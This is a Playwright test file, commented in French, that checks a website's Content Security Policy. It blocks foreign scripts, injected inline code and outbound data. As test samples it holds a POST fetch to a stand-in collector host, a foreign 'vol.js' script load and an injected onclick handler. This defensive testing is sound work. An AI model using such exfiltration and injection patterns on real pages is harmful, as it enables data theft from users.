// Politique de sécurité du contenu : le serveur de test envoie les en-têtes de
// `_headers`, comme Cloudflare. Tous les autres tests s'exécutent donc avec
// elle, et une erreur de console (ressource bloquée) les fait échouer. Ici : ce
// qui doit être bloqué l'est, et le SDK Supabase reste autorisé.
import { readFileSync } from "node:fs";
import { expect, test as base } from "@playwright/test";
import { PAGES, test } from "./fixtures.js";

const SDK_URL = readFileSync(
  new URL("../js/account.js", import.meta.url),
  "utf8",
).match(/SDK_URL = "([^"]+)"/)[1];

test.describe("Politique de sécurité du contenu", () => {
  for (const { path } of [...PAGES, { path: "/hybride.html" }]) {
    test(`${path} : rien n'est bloqué au chargement`, async ({ page }) => {
      await page.addInitScript(() => {
        const key = "__violations";
        document.addEventListener("securitypolicyviolation", (event) => {
          const list = JSON.parse(sessionStorage.getItem(key) || "[]");
          list.push(`${event.effectiveDirective} ${event.blockedURI}`);
          sessionStorage.setItem(key, JSON.stringify(list));
        });
      });
      const response = await page.goto(path);
      expect(response.headers()["content-security-policy"]).toContain(
        "default-src 'self'",
      );
      await page.waitForLoadState("load");
      expect(
        await page.evaluate(() => sessionStorage.getItem("__violations")),
      ).toBeNull();
    });
  }
});

// Sans la fixture commune : ces tests provoquent des erreurs de console. Tout
// ce qui n'est pas le serveur local est intercepté, rien ne sort sur internet.
base.describe("Contenu étranger", () => {
  const reached = [];

  base.beforeEach(async ({ page, baseURL }) => {
    reached.length = 0;
    await page.route(
      (url) => url.origin !== new URL(baseURL).origin,
      (route) => {
        reached.push(route.request().url());
        return route.fulfill({
          status: 200,
          contentType: /\.js$/.test(route.request().url())
            ? "text/javascript"
            : "text/css",
          headers: { "access-control-allow-origin": "*" },
          body: /\.js$/.test(route.request().url())
            ? "window.__foreign = true;"
            : "",
        });
      },
    );
    await page.goto("/404.html");
  });

  const load = (page, src) =>
    page.evaluate(
      (url) =>
        new Promise((resolve) => {
          const script = document.createElement("script");
          script.src = url;
          script.onload = () => resolve("chargé");
          script.onerror = () => resolve("bloqué");
          document.head.append(script);
        }),
      src,
    );

  base("un script d'un autre site est bloqué", async ({ page }) => {
    const foreign = "https://exemple.invalid/vol.js";
    expect(await load(page, foreign)).toBe("bloqué");
    expect(await page.evaluate(() => window.__foreign)).toBeUndefined();
    expect(reached).not.toContain(foreign);
  });

  base("un autre paquet du même CDN est bloqué", async ({ page }) => {
    const other = "https://cdn.jsdelivr.net/npm/autre-paquet@1.0.0/index.js";
    expect(await load(page, other)).toBe("bloqué");
    expect(reached).not.toContain(other);
  });

  base(
    "le SDK Supabase, à sa version exacte, est autorisé",
    async ({ page }) => {
      expect(await load(page, SDK_URL)).toBe("chargé");
      expect(await page.evaluate(() => window.__foreign)).toBe(true);
    },
  );

  base(
    "un script ou un gestionnaire injecté ne s'exécute pas",
    async ({ page }) => {
      await page.evaluate(() => {
        const script = document.createElement("script");
        script.textContent = "window.__injected = 'script';";
        document.body.append(script);
        const holder = document.createElement("div");
        holder.innerHTML =
          '<button id="piege" onclick="window.__injected = \'onclick\'">x</button>';
        document.body.append(holder);
        document.getElementById("piege").click();
      });
      expect(await page.evaluate(() => window.__injected)).toBeUndefined();
    },
  );

  base(
    "des données ne peuvent pas partir vers un autre site",
    async ({ page }) => {
      const target = "https://exemple.invalid/collecte";
      const result = await page.evaluate(
        (url) =>
          fetch(url, { method: "POST", body: "x" }).then(
            () => "envoyé",
            () => "bloqué",
          ),
        target,
      );
      expect(result).toBe("bloqué");
      expect(reached).not.toContain(target);
    },
  );
});
